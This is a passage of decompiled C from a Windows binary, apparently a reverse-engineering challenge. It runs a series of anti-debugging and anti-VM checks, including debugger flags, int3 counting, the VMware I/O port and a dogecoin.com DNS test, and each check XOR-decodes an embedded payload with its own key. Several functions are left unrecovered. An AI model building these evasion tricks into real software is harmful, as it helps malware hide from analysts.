  106, 7, 107, 87, 95, 50, 3, 7, 85, 11, 14, 104, 7, 81, 109, 84, 84, 82, 87, 40, 40, 57, 42, 20, 3, 64, 67, 12, 12, 53, 28, 22, 115, 9, 96, 
  21, 73, 82, 11, 4, 95, 25, 88, 22, 22, 118, 109, 12, 79, 39, 82, 125, 90, 63, 111, 65, 32, 46, 7, 109, 111, 90, 110, 41, 30, 80, 96, 82, 115, 
  24, 96, 83, 216, 91, 5, 24, 46, 75, 157, 94, 170, 77, 17, 110, 228, 92, 158, 97, 103, 31, 4, 10, 40, 125, 64, 111, 103, 9, 87, 94, 57, 95, 
  182, 4, 165, 61, 41, 84, 243, 88, 151, 57, 40, 117, 148, 12, 2, 45, 108, 34, 242, 64, 3, 96, 127, 94, 180, 73, 19, 49, 67, 44, 234, 115, 112, 
  23, 110, 75, 255, 46, 46, 49, 22, 53, 48, 119, 23, 58, 33, 6, 84, 103, 50, 17, 123, 56, 52, 107, 102, 75, 86, 103, 112, 31, 16, 9, 57, 54, 
  206, 105, 23, 126, 115, 11, 222, 109, 109, 56, 48, 124, 138, 105, 110, 34, 55, 124, 187, 116, 146, 84, 71, 99, 245, 50, 98, 95, 31, 94, 58, 
  59, 89, 79, 5, 18, 43, 102, 15, 113, 67, 29, 87, 57, 53, 23, 79, 53, 36, 42, 9, 8, 10, 61, 140, 66, 17, 115, 96, 14, 238, 50, 86, 12, 5, 86, 
  167, 97, 123, 101, 104, 18, 194, 103, 30, 127, 86, 92, 248, 53, 230, 124, 15, 22, 244, 55, 201, 24, 117, 24, 59, 94, 6, 21, 28, 12, 9, 65, 
  61, 63, 11, 44, 13, 6, 70, 78, 13, 75, 71, 92, 90, 70, 80, 47, 54, 11, 94, 117, 59, 74, 145, 9, 15, 30, 73, 90, 144, 82, 96, 86, 84, 87, 246, 
  18, 65, 84, 56, 9, 199, 70, 88, 51, 78, 42, 91, 73, 5, 66, 111, 126, 25, 19, 32, 69, 106, 44, 9, 12, 80, 83, 115, 17, 246, 30, 12, 101, 79, 
  103, 140, 100, 95, 39, 62, 124, 145, 91, 19, 56, 117, 37, 89, 14, 10, 91, 10, 126, 16, 31, 33, 18, 51, 89, 27, 72, 55, 34, 15, 90, 31, 122, 
  94, 15, 115, 122, 180, 65, 176, 49, 126, 6, 128, 83, 232, 27, 72, 124, 221, 64, 246, 23, 109, 19, 55, 51, 136, 77, 58, 56, 89, 11, 132, 60, 
  100, 18, 36, 101, 2, 1, 32, 59, 105, 47, 14, 42, 110, 5, 23, 86, 23, 123, 108, 23, 134, 123, 120, 50, 125, 93, 131, 21, 117, 44, 98, 96, 132, 
  12, 78, 114, 96, 96, 210, 115, 95, 88, 75, 126, 44, 108, 19, 31, 88, 120, 69, 117, 219, 50, 81, 3, 120, 102, 99, 102, 57, 33, 133, 125, 66, 
  24, 90, 111, 181, 112, 243, 111, 84, 114, 203, 11, 193, 86, 21, 125, 208, 17, 194, 43, 3, 22, 107, 117, 16, 122, 58, 26, 80, 27, 42, 39, 88, 
  94, 96, 49, 38, 41, 0, 0, 86, 22, 48, 23, 23, 98, 14, 86, 13, 126, 3, 91, 82, 78, 80, 29, 41, 101, 43, 98, 42, 54, 251, 80, 34, 42, 5, 52, 
  70, 96, 107, 68, 112, 28, 48, 74, 74, 38, 0, 3, 57, 37, 71, 30, 0, 106, 15, 78, 100, 21, 25, 29, 124, 28, 3, 28, 64, 0, 2, 41, 25, 64, 30, 
  19, 98, 110, 235, 89, 64, 87, 24, 77, 73, 57, 3, 5, 61, 89, 67, 50, 56, 59, 2, 59, 81, 94, 47, 28, 63, 29, 25, 24, 126, 46, 90, 53, 70, 42, 
  11, 11, 85, 66, 64, 14, 25, 64, 32, 25, 24, 64, 70, 43, 97, 86, 47, 32, 81, 103, 27, 48, 189, 58, 79, 57, 97, 80, 132, 30, 89, 7, 40, 25, 32, 
  106, 124, 94, 113, 25, 26, 127, 91, 110, 208, 61, 153, 16, 10, 38, 47, 94, 153, 2, 115, 99, 127, 98, 248, 71, 143, 47, 3, 82, 72, 0, 139, 
  123, 88, 94, 79, 23, 151, 35, 235, 86, 58, 117, 79, 73, 238, 24, 45, 99, 84, 17, 161, 22, 210, 122, 19, 23, 60, 59, 43, 27, 21, 40, 90, 76, 
  153, 43, 28, 111, 25, 10, 27, 127, 212, 68, 110, 88, 36, 53, 204, 123, 22, 61, 20, 13, 110, 98, 38, 2, 13, 6, 58, 75, 184, 29, 61, 126, 118, 
  74, 26, 119, 49, 58, 77, 54, 85, 85, 213, 64, 3, 106, 24, 123, 45, 45, 149, 19, 48, 2, 80, 36, 250, 0, 216, 46, 4, 3, 83, 51, 68, 110, 66, 
  110, 69, 20, 152, 101, 250, 38, 41, 33, 73, 83, 25, 108, 2, 16, 88, 16, 242, 74, 158, 105, 32, 39, 20, 96, 41, 114, 82, 78, 122, 84, 145, 26, 
  238, 74, 13, 29, 48, 51, 59, 78, 49, 22, 32, 60, 164, 52, 144, 30, 84, 86, 12, 50, 15, 45, 127, 11, 52, 88, 254, 31, 156, 78, 62, 110, 46, 
  17, 246, 68, 94, 111, 47, 74, 142, 83, 126, 43, 90, 94, 61, 82, 246, 3, 123, 35, 46, 20, 215, 69, 46, 31, 70, 112, 7, 86, 147, 29, 24, 38, 
  113, 35, 207, 43, 4, 100, 112, 122, 115, 22, 191, 68, 76, 98, 69, 19, 211, 5, 207, 106, 124, 46, 0, 88, 157, 120, 34, 79, 26, 43, 254, 100, 
  161, 5, 21, 115, 108, 10, 69, 55, 36, 81, 52, 120, 41, 81, 122, 7, 94, 14, 83, 3, 92, 43, 57, 25, 73, 40, 98, 40, 117, 105, 121, 102, 60, 93, 
  27, 121, 22, 32, 57, 58, 54, 46, 42, 108, 25, 47, 87, 89, 29, 113, 109, 18, 110, 16, 1, 122, 30, 68, 113, 69, 86, 88, 249, 55, 4, 43, 57, 54, 
  248, 4, 110, 122, 64, 82, 254, 52, 126, 91, 71, 23, 186, 71, 65, 22, 31, 114, 191, 88, 83, 26, 111, 58, 174, 67, 127, 1, 14, 31, 131, 78, 
  111, 100, 161, 120, 201, 119, 81, 94, 215, 20, 255, 27, 24, 53, 169, 76, 166, 90, 51, 88, 210, 65, 159, 39, 98, 123, 218, 54, 134, 106, 111}; // its end is not proven
unsigned int dword_519438 = 0x106240;
struct data_519464 data_519464;
int dword_5194d0;
int dword_5194d8;
int dword_519574;
int dword_519578;
int dword_51957c;
int dword_519580;
int dword_519584;
int dword_519588;
int dword_51958c;
int dword_519590;
int dword_519598;
int dword_51959c;
struct data_519794 data_519794;
unsigned __int16 word_519e64;
unsigned __int16 word_519e66;
unsigned __int16 word_519e68;
unsigned __int16 word_519e6a;
unsigned __int16 word_519e6c;
unsigned __int16 word_519e6e;
unsigned __int16 word_519e70;
unsigned __int16 word_519e72;
unsigned __int16 word_519eb8;
unsigned __int16 word_519eba;
unsigned __int16 word_519ebc;
unsigned __int16 word_519ebe;
unsigned __int16 word_519ec0;
unsigned __int16 word_519ec2;
unsigned __int16 word_519ec4;
unsigned __int16 word_519ec6;
int dword_519ecc;
int dword_519ed4;
struct data_519ed8 data_519ed8;
int dword_51a174;
int dword_51a178;
unsigned int dword_51a194;
__declspec(align(16)) struct data_51a1a0 data_51a1a0;
#pragma pack(pop)


// called before main: the constructors of the variables of the program
#pragma section(".CRT$XCU", read)
__declspec(allocate(".CRT$XCU")) void (__cdecl *const startup_1)(void) = (void (__cdecl *)(void))sub_406e63;
#ifdef _M_IX86
#pragma comment(linker, "/include:_startup_1")
#else
#pragma comment(linker, "/include:startup_1")
#endif
__declspec(allocate(".CRT$XCU")) void (__cdecl *const startup_2)(void) = (void (__cdecl *)(void))sub_409907;
#ifdef _M_IX86
#pragma comment(linker, "/include:_startup_2")
#else
#pragma comment(linker, "/include:startup_2")
#endif
__declspec(allocate(".CRT$XCU")) void (__cdecl *const startup_3)(void) = (void (__cdecl *)(void))sub_40b4a6;
#ifdef _M_IX86
#pragma comment(linker, "/include:_startup_3")
#else
#pragma comment(linker, "/include:startup_3")
#endif
__declspec(allocate(".CRT$XCU")) void (__cdecl *const startup_4)(void) = (void (__cdecl *)(void))sub_406f75;
#ifdef _M_IX86
#pragma comment(linker, "/include:_startup_4")
#else
#pragma comment(linker, "/include:startup_4")
#endif

void __cdecl sub_401000(int a1, int a2, unsigned int a3)
{
  unsigned int count;
  unsigned int v2;

  count = dword_519438;
  for (v2 = 0; v2 < count; v2++) {
    *(_BYTE *)(v2 + a2) ^= *(_BYTE *)(v2 % a3 + a1);
  }
  return;
}


int __cdecl sub_401030(void)
{
  int v1;
  unsigned int count;
  unsigned int v3;
  unsigned int v4;

  v1 = IsDebuggerPresent();
  count = dword_519438;
  if (v1 == 0) {
    for (v3 = 0; v3 < count; v3++) {
      *(_BYTE *)(v3 + (int)&byte_4131f8) ^= *(_BYTE *)(v3 % 19 + (int)&byte_413060);
    }
    return 1;
  }
  for (v4 = 0; v4 < count; v4++) {
    // never ran
    *(_BYTE *)(v4 + (int)&byte_4131f8) ^= *(_BYTE *)(v4 % 13 + (int)&byte_413074);
  }
  return 1;
}


int __cdecl sub_4010c0(void)
{
  int v1;

  if (*(_BYTE *)(__readfsdword(48) + 2) == 1) {
    v1 = 1;
  }
  else {
    v1 = 0;
  }
  if (v1 == 0) {
    sub_401000(&byte_41308c,&byte_4131f8, dword_4130a4);
    return v1;
  }
  sub_401000(&byte_413094,&byte_4131f8, dword_4130a8);
  return v1;
}

// 0x1130 not written: asm_sidt


void __cdecl sub_4011d0(void)
{
  int var_14 [2];

  // right only while nothing it calls raises an exception: what it does then is not written
  var_14[1] = (int)sub_404900;
  var_14[0] = __readfsdword(0);
  __indword(22104);
}


int __cdecl sub_4012a0(void)
{
  int error_code;
  unsigned int count;
  unsigned int v3;
  unsigned int v4;

  SetLastError(4660);
  OutputDebugStringW("bah!");
  error_code = GetLastError();
  count = dword_519438;
  if (error_code != 4660) {
    // never ran
    v3 = 0;
    while (v3 < count) {
      *(_BYTE *)(v3 + (int)&byte_4131f8) ^= *(_BYTE *)(v3 % 27 + (int)&byte_4130dc);
      v3++;
    }
    return 1;
  }
  for (v4 = 0; v4 < count; v4++) {
    *(_BYTE *)(v4 + (int)&byte_4131f8) ^= *(_BYTE *)(v4 % 28 + (int)&byte_4130f8);
  }
  return 1;
}


int __cdecl sub_401350(void)
{
  int v1;
  unsigned int v2;
  unsigned int count;
  unsigned int v4;
  unsigned int count2;
  unsigned int v6;

  v1 = 0;
  for (v2 = (unsigned int)sub_401030; v2 < (unsigned int)sub_401780; v2++) {
    if (*(_BYTE *)v2 == 204) {
      v1++;
    }
  }
  if (v1 == 85) {
    // never ran
    count = dword_519438;
    for (v4 = 0; v4 < count; v4++) {
      *(_BYTE *)(v4 + (int)&byte_4131f8) ^= *(_BYTE *)(v4 % 26 + (int)&byte_41311c);
    }
    return 0;
  }
  count2 = dword_519438;
  for (v6 = 0; v6 < count2; v6++) {
    *(_BYTE *)(v6 + (int)&byte_4131f8) ^= *(_BYTE *)(v6 % 17 + (int)&byte_413138);
  }
  return 0;
}


int __cdecl sub_4013f0(void)
{
  int v1;

  if (*(int *)(__readfsdword(48) + 104) == 112) {
    v1 = 1;
  }
  else {
    v1 = 0;
  }
  if (v1 != 0) {
    sub_401000(&byte_413158,&byte_4131f8, dword_41317c);
    return v1;
  }
  sub_401000(&byte_413154,&byte_4131f8, dword_413178);
  return v1;
}


int __fastcall sub_401460(int a1)
{
  int v1;
  unsigned int count;
  unsigned int v3;
  unsigned int count2;
  unsigned int v5;
  _BYTE var_C [8];

  sub_402650(a1, var_C);
  v1 = sub_402548(var_C);
  if (*(int *)(v1 + 24) != 5) {
    count = dword_519438;
    for (v3 = 0; v3 < count; v3++) {
      *(_BYTE *)(v3 + (int)&byte_4131f8) ^= *(_BYTE *)((v3 & 3) + (int)&byte_41318c);
    }
    return 1;
  }
  count2 = dword_519438;
  for (v5 = 0; v5 < count2; v5++) {
    // never ran
    *(_BYTE *)(v5 + (int)&byte_4131f8) ^= *(_BYTE *)(v5 % 9 + (int)&byte_413180);
  }
  return 1;
}

// 0x14f0 not written: it receives a value in a register no convention of C uses, and nothing in the program calls it


int __cdecl sub_401590(void)
{
  int v1;
  unsigned int count;
  unsigned int v3;
  int v4;
  int v5;
  unsigned __int8 v6;
  unsigned int count2;
  unsigned int v8;
  unsigned int count3;
  unsigned int v10;
  _BYTE var_19C [404];

  WS2_32_115(514, var_19C);
  v1 = WS2_32_52("www.dogecoin.com");
  if (*(_WORD *)(v1 + 8) != 2) {
    // never ran
    count = dword_519438;
    for (v3 = 0; v3 < count; v3++) {
      *(_BYTE *)(v3 + (int)&byte_4131f8) ^= *(_BYTE *)(v3 % 12 + (int)&byte_4131cc);
    }
    return 1;
  }
  v4 = WS2_32_12(*(int *)*(int *)*(int *)(v1 + 12));
  v5 = (int)"127.0.0.1";
  while (*(_BYTE *)v4 == *(_BYTE *)v5) {
    // never ran
    if (*(_BYTE *)v4 != 0) {
      v6 = *(_BYTE *)(v4 + 1);
      if (v6 != *(_BYTE *)(v5 + 1)) {
        break;
      }
      v4 += 2;
      v5 += 2;
      if (v6 != 0) {
        continue;
      }
    }
    count2 = dword_519438;
    for (v8 = 0; v8 < count2; v8++) {
      *(_BYTE *)(v8 + (int)&byte_4131f8) ^= *(_BYTE *)(v8 % 12 + (int)&byte_4131cc);
    }
    return 1;
  }
  count3 = dword_519438;
  for (v10 = 0; v10 < count3; v10++) {
    // never ran
    *(_BYTE *)(v10 + (int)&byte_4131f8) ^= *(_BYTE *)((v10 & 0xf) + (int)&byte_4131bc);
  }
  return 1;
}

// 0x1af0 not written: some of its ways are not known


void __cdecl sub_401c1c(void)
{
  int in_RCX;
  int in_RAX;
  int in_RDX;
  int unaff_RBX;
  int unaff_RSI;
  int unaff_RDI;
  int in_stack_fffffcd4;
  int unaff_RBP;
  int in_stack_0;
  int v1;
  int process;

  if (in_RCX == dword_41203c) {
    return;
  }
  dword_519588 = in_RAX;
  dword_519584 = in_RCX;
  dword_519580 = in_RDX;
  dword_51957c = unaff_RBX;
  dword_519578 = unaff_RSI;
  dword_519574 = unaff_RDI;
  asm_mov();
  !asm_mov();
  asm_mov();
  !asm_mov();
  asm_mov();
  !asm_mov();
  asm_mov();
  !asm_mov();
  asm_mov();
  !asm_mov();
  asm_mov();
  !asm_mov();
  asm_pushfd();
  !asm_pushfd();
  dword_519598 = in_stack_fffffcd4;
  dword_51958c = unaff_RBP;
  dword_519590 = in_stack_0;
  dword_51959c = 0 + 4;
  dword_5194d8 = 65537;
  dword_51948c = in_stack_0;
  dword_519480 = -0x3ffffbf7;
  dword_519484 = 1;
  v1 = IsDebuggerPresent();
  dword_5194d0 = v1;
  sub_407c35();
  SetUnhandledExceptionFilter(0);
  UnhandledExceptionFilter(&off_40e1ec);
  if (dword_5194d0 == 0) {
    // never ran
    sub_407c35();
  }
  process = GetCurrentProcess();
  TerminateProcess(process,-0x3ffffbf7);
  return;
}


int __cdecl sub_401c2b(unsigned int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;

  if (a1 > 0xffffffe0U) {
    sub_402fbb(a1);
    v1 = sub_402f63();
    *(int *)v1 = 12;
    return 0;
  }
  while (true) {
    if (dword_519e00 == 0) {
      // never ran
      sub_402eca();
      sub_402d1b(30);
      sub_402a35(255);
    }
    if (a1 == 0) {
      // never ran
      v2 = 1;
    }
    else {
      v2 = a1;
    }
    v3 = HeapAlloc(dword_519e00, 0, v2);
    if (v3 == 0) {
      // never ran
      if (dword_519e08 != 0) {
        v4 = sub_402fbb(a1);
        if (v4 == 0) {
          break;
        }
        continue;
      }
      v5 = sub_402f63();
      *(int *)v5 = 12;
LABEL_401c9b:
      v6 = sub_402f63();
      *(int *)v6 = 12;
    }
    return v3;
  }
  goto LABEL_401c9b;
}


int __cdecl sub_4022c0(int a1, int a2)
{
  int v1;
  unsigned int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  unsigned int v7;
  int v8;
  int v9;
  int v10;
  int v11;
  int v12;
  unsigned int v13;
  int v14;
  int v15;
  __int64 v16;
  __int64 v17;
  int v18;
  unsigned int v19;
  int v20;
  __int64 v21;
  __int64 v22;
  int v23;
  unsigned int v24;
  int v25;
  __int64 v26;
  __int64 v27;
  int v28;
  int v29;
  int v30;
  int v31;
  unsigned int v32;
  int v33;
  int v34;
  int v35;
  int var_18 [2];
  int var_10;
  int var_C_1;
  int var_8;

  var_C_1 = 0;
  var_10 = 0;
  var_8 = 0;
  if (a1 != 0) {
    sub_406850(a1, 255, 36);
    if (a2 != 0) {
      v1 = *(int *)(a2 + 4);
      v2 = *(_DWORD *)a2;
      if (v1 <= 0 && v1 < 0) {
        goto LABEL_402336;
      }
      if (v1 < 7 || v1 < 8 && v2 < 0x93407000U) {
        sub_4064e2();
        v3 = sub_4067ab(&var_C_1);
        if (v3 == 0) {
          v4 = sub_4067d8(&var_10);
          if (v4 == 0) {
            v5 = sub_406805(&var_8);
            if (v5 == 0) {
              v6 = *(int *)(a2 + 4);
              v7 = *(_DWORD *)a2;
              if (v6 < 0 || v6 < 1 && v7 < 0x3f481) {
                // never ran
                v8 = sub_406572(a1, a2);
                if (v8 != 0) {
                  return v8;
                }
                if (var_C_1 != 0) {
                  v9 = sub_406531(a1);
                  if (v9 != 0) {
                    v10 = var_8 + var_10;
                    *(int *)(a1 + 32) = 1;
                    v11 = *(int *)a1;
                    v12 = (v11 >> 31) - (v10 >> 31) - ((unsigned int)v11 < (unsigned int)v10);
                    v13 = v11 - v10;
                    goto LABEL_402446;
                  }
                }
                v14 = *(int *)a1;
                v15 = var_8;
                v12 = (v14 >> 31) - (v15 >> 31) - (unsigned int)((unsigned int)v14 < (unsigned int)v15);
                v13 = v14 - v15;
LABEL_402446:
                v16 = sub_406980(v13, v12, 60, 0);
                *(int *)a1 = (int)v16;
                if ((int)v16 <= -1) {
                  v13 -= 60;
                  *(int *)a1 = (int)v16 + 60;
                  v12 = v12 + (unsigned int)(v13 < 0xffffffc4U) - 1;
                }
                v17 = sub_4068d0(v13, v12, 60, 0);
                v18 = *(int *)(a1 + 4);
                v19 = (unsigned int)v17 + (unsigned int)v18;
                v20 = (int)((unsigned __int64)v17 >> 32) + (v18 >> 31) + (v19 < (unsigned int)v18);
                v21 = sub_406980(v19, v20, 60, 0);
                *(int *)(a1 + 4) = (int)v21;
                if ((int)v21 <= -1) {
                  v19 -= 60;
                  *(int *)(a1 + 4) = (int)v21 + 60;
                  v20 = v20 + (unsigned int)(v19 < 0xffffffc4U) - 1;
                }
                v22 = sub_4068d0(v19, v20, 60, 0);
                v23 = *(int *)(a1 + 8);
                v24 = (unsigned int)v22 + (unsigned int)v23;
                v25 = (int)((unsigned __int64)v22 >> 32) + (v23 >> 31) + (v24 < (unsigned int)v23);
                v26 = sub_406980(v24, v25, 24, 0);
                *(int *)(a1 + 8) = (int)v26;
                if ((int)v26 <= -1) {
                  v24 -= 24;
                  *(int *)(a1 + 8) = (int)v26 + 24;
                  v25 = v25 + (unsigned int)(v24 < 0xffffffe8U) - 1;
                }
                v27 = sub_4068d0(v24, v25, 24, 0);
                if ((int)((unsigned __int64)v27 >> 32) < 0) {
                  v28 = *(int *)(a1 + 12) + (int)v27;
                  *(int *)(a1 + 12) = v28;
                  *(int *)(a1 + 24) = ((int)v27 + *(int *)(a1 + 24) + 7) % 7;
                  if (v28 <= 0) {
                    *(int *)(a1 + 28) += (int)v27 + 365;
                    (*(int *)(a1 + 20))--;
                    *(int *)(a1 + 12) = v28 + 31;
                    *(int *)(a1 + 16) = 11;
                    goto LABEL_4024f7;
                  }
                }
                else {
                  if ((int)((unsigned __int64)v27 >> 32) <= 0 && (int)v27 == 0) {
                    goto LABEL_4024f7;
                  }
                  *(int *)(a1 + 12) += (int)v27;
                  *(int *)(a1 + 24) = (*(int *)(a1 + 24) + (int)v27) % 7;
                }
                *(int *)(a1 + 28) += (int)v27;
              }
              else {
                v29 = var_8;
                var_18[0] = v7 - v29;
                var_18[1] = v6 - (v29 >> 31) - (unsigned int)(v7 < (unsigned int)v29);
                v8 = sub_406572(a1, var_18);
                if (v8 != 0) {
                  return v8;
                }
                if (var_C_1 != 0) {
                  v30 = sub_406531(a1);
                  if (v30 != 0) {
                    // never ran
                    v31 = var_10;
                    v32 = (unsigned int)var_18[0];
                    var_18[0] = v32 - v31;
                    var_18[1] = var_18[1] - (v31 >> 31) - (unsigned int)(v32 < (unsigned int)v31);
                    v8 = sub_406572(a1, var_18);
                    if (v8 != 0) {
                      return v8;
                    }
                    *(int *)(a1 + 32) = 1;
                  }
                }
              }
LABEL_4024f7:
              v8 = 0;
              return v8;
            }
          }
        }
        sub_4031f6();
      }
LABEL_402336:
      v33 = sub_402f63();
      *(int *)v33 = 22;
    }
    else {
      // never ran
      v34 = sub_402f63();
      *(int *)v34 = 22;
      sub_403248();
    }
    v8 = 22;
    return v8;
  }
  v35 = sub_402f63();
  *(int *)v35 = 22;
  sub_403248();
  return 22;
}


int __cdecl sub_402548(int a1)
{
  unsigned int v1;

  v1 = sub_406a32();
  if (v1 == 0) {
    return v1;
  }
  return (unsigned int)(sub_4022c0(v1, a1) != 0) - 1 & v1;
}


__int64 __cdecl sub_402650(int a1, int a2)
{
  unsigned int v1;
  __int64 v2;
  unsigned int v3;
  int v4;
  int var_C_2 [2];

  var_C_2[1] = a1;
  var_C_2[0] = a1;
  GetSystemTimeAsFileTime(var_C_2);
  v1 = (unsigned int)var_C_2[0];
  v2 = sub_406c00(v1 + 0x2ac18000, var_C_2[1] + (unsigned int)(v1 > 0xd53e7fffU) - 0x19db1df, 10000000, 0);
  v3 = (unsigned int)v2;
  v4 = (int)((unsigned __int64)v2 >> 32);
  if (v4 >= 7 && (v4 >= 8 || v3 >= 0x93407000U)) {
    // never ran
    v2 = -1;
  }
  if (a2 == 0) {
    return v2;
  }
  *(__int64 *)a2 = v2;
  return v2;
}

// 0x28fa not written: a function that opens the stack and does not come back after its call


int __cdecl sub_402a4d(void)
{

  return sub_407db7(8);
}


int __cdecl sub_402a56(void)
{

  return sub_407cde(8);
}


int __cdecl sub_402a5f(void)
{
  int v1;

  v1 = sub_407726();
  sub_402fac(v1);
  sub_4030be(v1);
  sub_408048(v1);
  sub_408039(v1);
  sub_407e34(v1);
  return sub_407e23();
}


int __cdecl sub_402a92(unsigned int a1, unsigned int a2)
{
  int v1;
  int v2;

  v1 = 0;
  while (a1 < a2 && v1 == 0) {
    v2 = *(int *)a1;
    if (v2 != 0) {
      v1 = (int)(*(code *)v2)();
    }
    a1 += 4;
  }
  return v1;
}

// 0x2ab6 not written: an address of the stack that was not seen as such: -4


int __cdecl sub_402f03(void)
{
  int heap;

  heap = HeapCreate(0, 4096, 0);
  dword_519e00 = heap;
  return heap != 0;
}


int __cdecl sub_402fac(int a1)
{

  dword_519e04 = a1;
  return a1;
}


int __cdecl sub_4030be(int a1)
{

  dword_519e0c = a1;
  return a1;
}


void __cdecl sub_403258(int a1)
{
  int v1;
  int v2;
  int error_code;
  int v4;

  if (a1 == 0) {
    return;
  }
  v1 = HeapFree(dword_519e00, 0, a1);
  if (v1 != 0) {
    return;
  }
  v2 = sub_402f63();
  error_code = GetLastError();
  v4 = sub_402f21(error_code);
  *(int *)v2 = v4;
  return;
}


int __cdecl sub_4037d8(int a1)
{
  int v1;
  int v2;
  int v3;
  unsigned int v4;
  unsigned int v5;
  int v6;
  int v7;

  v1 = dword_5197b4;
  if (dword_51b324 == 0) {
    return 0;
  }
  if (v1 == 0) {
    // never ran
    if (dword_5197bc == 0) {
      v2 = 0;
      return v2;
    }
    v3 = sub_409078();
    if (v3 != 0) {
      v2 = 0;
      return v2;
    }
    v1 = dword_5197b4;
    if (v1 == 0) {
      v2 = 0;
      return v2;
    }
  }
  if (a1 != 0) {
    v4 = sub_4081d0(a1);
    while (*(int *)v1 != 0) {
      v5 = sub_4081d0(*(int *)v1);
      if (v5 > v4) {
        v6 = *(int *)v1;
        if (*(_BYTE *)(v6 + v4) == '=') {
          v7 = sub_40905e(v6, a1, v4);
          if (v7 == 0) {
            // never ran
            v2 = *(int *)v1 + v4 + 1;
            return v2;
          }
        }
      }
      v1 += 4;
    }
  }
  v2 = 0;
  return v2;
}


int __fastcall sub_403bbb(int a1, int a2, int a3)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;

  *(_BYTE *)(a1 + 12) = 0;
  if (a3 != 0) {
    *(int *)a1 = *(int *)a3;
    *(int *)(a1 + 4) = *(int *)(a3 + 4);
    return a1;
  }
  v1 = sub_4078d6();
  *(int *)(a1 + 8) = v1;
  v2 = *(int *)(v1 + 108);
  *(int *)a1 = v2;
  *(int *)(a1 + 4) = *(int *)(v1 + 104);
  if (v2 != dword_412e30 && (*(int *)(v1 + 112) & unk_412be8) == 0) {
    // never ran
    v3 = sub_409be5();
    *(int *)a1 = v3;
  }
  if (*(int *)(a1 + 4) != dword_412af0 && (*(int *)(*(int *)(a1 + 8) + 112) & unk_412be8) == 0) {
    // never ran
    v4 = sub_409464();
    *(int *)(a1 + 4) = v4;
  }
  v5 = *(int *)(a1 + 8);
  if ((unsigned __int8)(*(_BYTE *)(v5 + 112) & 2) != 0) {
    return a1;
  }
  *(int *)(v5 + 112) |= 2;
  *(_BYTE *)(a1 + 12) = 1;
  return a1;
}


void __cdecl sub_4048a0(_QWORD a1, int a2)
{
  int v1;
  int unaff_RBX;
  int unaff_RSI;
  int unaff_RDI;
  int in_stack_0;
  _BYTE auStack_res8 [4];

  // right only while nothing it calls raises an exception: what it does then is not written
  v1 = (int)(unsigned int)_alloca((unsigned int)a2 + 240);
  *(int *)(v1 + 108) = unaff_RBX;
  *(int *)(v1 + 104) = unaff_RSI;
  *(int *)(v1 + 100) = unaff_RDI;
  *(int *)(v1 + 96) = dword_41203c ^ (int)auStack_res8;
  *(int *)(v1 + 92) = in_stack_0;
  UNRECOVERED(in_stack_0);
}


void __cdecl sub_4048e5(void)
{
  int unaff_RBP;
  int in_stack_0;

  // right only while nothing it calls raises an exception: what it does then is not written
  *(int *)unaff_RBP = in_stack_0;
  UNRECOVERED(in_stack_0);
}


__int64 __fastcall sub_404f52(int a1)
{

  return (*(unsigned __int64 (__fastcall *)(int, int))a1)(a1, 0);
}

// 0x4f69 not written: it jumps to an address that is computed


int __fastcall sub_404f82(int a1, int a2)
{

  return RtlUnwind(a1, sub_404f96, a2, 0);
}

// 0x5e01 not written: a function that opens the stack and does not come back after its call


int __cdecl sub_406084(void)
{

  return sub_407cde(7);
}


int __cdecl sub_406114(int a1, int a2, int a3, int a4, int a5, int a6, int a7, int a8, int a9, int a10, int a11)
{
  int v1;
  unsigned __int8 v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  unsigned __int8 v8;
  int v9;
  int v10;
  int v11;
  int v12;
  int v13;
  int v14;
  int v15;
  int v16;
  int v17;
  int var_8;

  var_8 = 0;
  if (a4 != 1) {
    // never ran
    v1 = (int)(a5 & 0x80000003U);
    if (v1 > -1) {
      v2 = v1 == 0;
    }
    else {
      v2 = (v1 - 1 | 0xfffffffcU) == -1;
    }
    if (v2 != 0 && a5 % 100 != 0) {
      v3 = a5 / 100;
    }
    else {
      v4 = a5 + 1900;
      v3 = v4 / 400;
      if (v4 % 400 != 0) {
        v5 = *(int *)(a1 * 4 + (int)&dword_412e80);
        goto LABEL_40626b;
      }
    }
    v5 = *(int *)(a1 * 4 + (int)&dword_412e4c);
LABEL_40626b:
    v6 = v5 + a8;
  }
  else {
    v7 = (int)(a5 & 0x80000003U);
    if (v7 <= -1) {
      // never ran
      v7 = (int)(v7 - 1 | 0xfffffffcU) + 1;
    }
    v8 = v7 == 0;
    if ((v8 == 0 || a5 % 100 == 0) && (a5 + 1900) % 400 != 0) {
      v9 = a1 << 2;
      v10 = *(int *)(v9 + (int)&dword_412e80);
    }
    else {
      // never ran
      v9 = a1 << 2;
      v10 = *(int *)(v9 + (int)&dword_412e4c);
    }
    v11 = a5 - 1;
    v12 = (a5 + (v11 >> 31 & 3) - 1 >> 2) + v10 + ((a5 + 299) / 400 - v11 / 100);
    v13 = (a5 * 365 + v12 - 25562) % 7;
    v3 = a6 * 7 - v13 + a7;
    if (a7 < v13) {
      v6 = v10 + v3 + 1;
    }
    else {
      v6 = v10 + v3 - 6;
    }
    if (a6 == 5) {
      if ((v7 != 0 || a5 % 100 == 0) && (a5 + 1900) % 400 != 0) {
        v3 = *(int *)(v9 + (int)&dword_412e84);
      }
      else {
        // never ran
        v3 = *(int *)(v9 + (int)&dword_412e50);
      }
      if (v6 > v3) {
        v6 -= 7;
      }
    }
  }
  v14 = ((a2 * 60 + a9) * 60 + a10) * 1000 + a11;
  if (a3 != 1) {
    dword_412470 = v6;
    dword_412474 = v14;
    v15 = sub_4067d8(&var_8);
    if (v15 != 0) {
      // never ran
      sub_4031f6();
    }
    v16 = var_8 * 1000;
    v17 = dword_412474 + v16;
    dword_412474 = v17;
    if (v17 > -1) {
      if (dword_412474 >= 86400000) {
        // never ran
        dword_412474 -= 86400000;
        dword_412470++;
      }
      v16 = 86400000;
    }
    else {
      // never ran
      dword_412474 += 86400000;
      dword_412470--;
    }
    dword_41246c = a5;
    return v16;
  }
  dword_412464 = v6;
  dword_412468 = v14;
  dword_412460 = a5;
  return v3;
}


int __cdecl sub_40630b(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  unsigned __int16 v7;
  unsigned __int16 v8;
  unsigned __int16 v9;
  unsigned __int16 v10;
  int v11;
  unsigned __int16 v12;
  unsigned __int16 v13;
  unsigned __int16 v14;
  unsigned __int16 v15;
  unsigned __int16 v16;
  unsigned __int16 v17;
  unsigned __int16 v18;
